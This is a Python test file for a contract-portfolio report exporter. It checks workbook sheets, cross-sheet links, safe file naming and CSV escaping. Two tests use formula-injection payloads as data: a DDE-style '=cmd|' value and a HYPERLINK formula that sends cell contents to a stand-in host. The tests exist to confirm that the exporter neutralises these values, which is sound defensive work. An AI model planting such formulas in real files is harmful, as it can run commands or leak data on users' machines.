from __future__ import annotations

import csv
import io
import zipfile
from datetime import date
from pathlib import Path
from xml.etree import ElementTree

import pytest

from lexnext.portfolio import Cell, Listing, Portfolio, Row, Source, to_csv, to_workbook
from lexnext.portfolio.report import free_name

from .samples import row

TODAY = date(2026, 12, 24)
NS = {"m": "http://schemas.openxmlformats.org/spreadsheetml/2006/main"}


def pages(data: bytes) -> list[list[list[str]]]:
    archive = zipfile.ZipFile(io.BytesIO(data))
    found = []
    for number in range(1, 6):
        sheet = ElementTree.fromstring(archive.read(f"xl/worksheets/sheet{number}.xml"))
        rows = sheet.iterfind(".//m:row", NS)
        found.append([["".join(c.itertext()) for c in r.iterfind("m:c", NS)] for r in rows])
    return found


def portfolio(*rows: Row) -> Portfolio:
    return Portfolio(rows, Listing(), len(rows))


def test_every_page_says_what_it_should() -> None:
    bad = Row("bad.pdf", "failed", problems=("the file is damaged",))
    contracts, dates, sources, problems, _ = pages(to_workbook(portfolio(row(), bad), TODAY))
    line = dict(zip(contracts[0], contracts[1], strict=True))
    assert line["To check"] == "Largest amount"
    assert line["Governing law"] == "not found"
    assert contracts[2][:3] == ["bad.pdf", "no", "the file is damaged"]
    assert dates[1][2:5] == ["a.txt", "Due: by 30 June 2027", "found"]
    assert sources[1][5:8] == ["1.2", "4", "made on 1 May 2026"]
    assert problems[1] == ["bad.pdf", "no", "the file is damaged"]


def test_links_lead_from_the_value_to_its_words() -> None:
    archive = zipfile.ZipFile(io.BytesIO(to_workbook(portfolio(row()), TODAY)))
    text = archive.read("xl/worksheets/sheet1.xml").decode()
    assert text.count('location="Sources!A') == 3
    assert "Check: two currencies." in text


def test_csv_text_cannot_become_a_formula() -> None:
    evil = row("=cmd|x.txt", cells={"parties": Cell("@SUM(A1)", "found")})
    data = to_csv(portfolio(evil))
    (line,) = csv.DictReader(io.StringIO(data.decode("utf-8-sig")))
    assert line["File"] == "'=cmd|x.txt"
    assert line["Parties"] == "'@SUM(A1)"


@pytest.mark.parametrize("split", [",", ";", "\t", "|"])
@pytest.mark.parametrize("before", [";", "; ", "\t", "\n", ';"', "|", ";\u00a0"])
@pytest.mark.parametrize("mark", ["=", "+", "-", "@"])
def test_csv_stays_harmless_however_it_is_split(split: str, before: str, mark: str) -> None:
    evil = f'ended early{before}{mark}HYPERLINK("http://x?"&A1,"x");{mark}1'
    cells = {"parties": Cell(evil, "check", (evil,), (Source(0, 9, evil),))}
    data = to_csv(portfolio(row(f"{evil}.txt", cells=cells, problems=(evil,))))
    for line in csv.reader(io.StringIO(data.decode("utf-8-sig"), newline=""), delimiter=split):
        for cell in line:
            assert not cell.strip(' \t\r\n"\u00a0').startswith(("=", "+", "-", "@"))


def test_a_workbook_that_somebody_saved_is_kept(tmp_path: Path) -> None:
    path = tmp_path / "out.xlsx"
    assert free_name(path) == path
    path.write_bytes(to_workbook(portfolio(row()), TODAY))
    assert free_name(path) == path
    with zipfile.ZipFile(path, "a") as archive:  # Excel adds this when it saves
        archive.writestr("docProps/app.xml", "<x/>")
    assert free_name(path).name == "out (2).xlsx"
